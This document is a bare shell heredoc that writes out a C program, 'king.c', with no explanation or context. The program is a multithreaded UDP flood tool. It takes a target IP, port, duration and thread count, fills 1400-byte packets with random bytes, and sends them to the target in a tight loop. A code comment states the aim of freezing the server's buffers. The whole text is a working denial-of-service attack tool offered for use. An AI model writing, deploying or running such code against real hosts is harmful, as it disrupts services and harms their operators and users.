cat <<EOF > king.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <unistd.h>
#include <time.h>

void *send_packets(void *arg) {
    char **args = (char **)arg;
    char *ip = args[0];
    int port = atoi(args[1]);
    int duration = atoi(args[2]);

    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    struct sockaddr_in servaddr;
    memset(&servaddr, 0, sizeof(servaddr));
    servaddr.sin_family = AF_INET;
    servaddr.sin_port = htons(port);
    servaddr.sin_addr.s_addr = inet_addr(ip);

    char packet[1400]; // Big packets for server buffer freeze
    for (int i = 0; i < sizeof(packet); i++) packet[i] = rand() % 256;

    time_t end_time = time(NULL) + duration;
    while (time(NULL) < end_time) {
        sendto(sock, packet, sizeof(packet), 0, (const struct sockaddr *)&servaddr, sizeof(servaddr));
        sendto(sock, packet, sizeof(packet), 0, (const struct sockaddr *)&servaddr, sizeof(servaddr));
    }
    close(sock);
    return NULL;
}

int main(int argc, char *argv[]) {
    if (argc != 5) return 0;
    int threads = atoi(argv[4]);
    pthread_t tid[threads];
    for (int i = 0; i < threads; i++) pthread_create(&tid[i], NULL, send_packets, (void *)&argv[1]);
    for (int i = 0; i < threads; i++) pthread_join(tid[i], NULL);
    return 0;
}
EOF
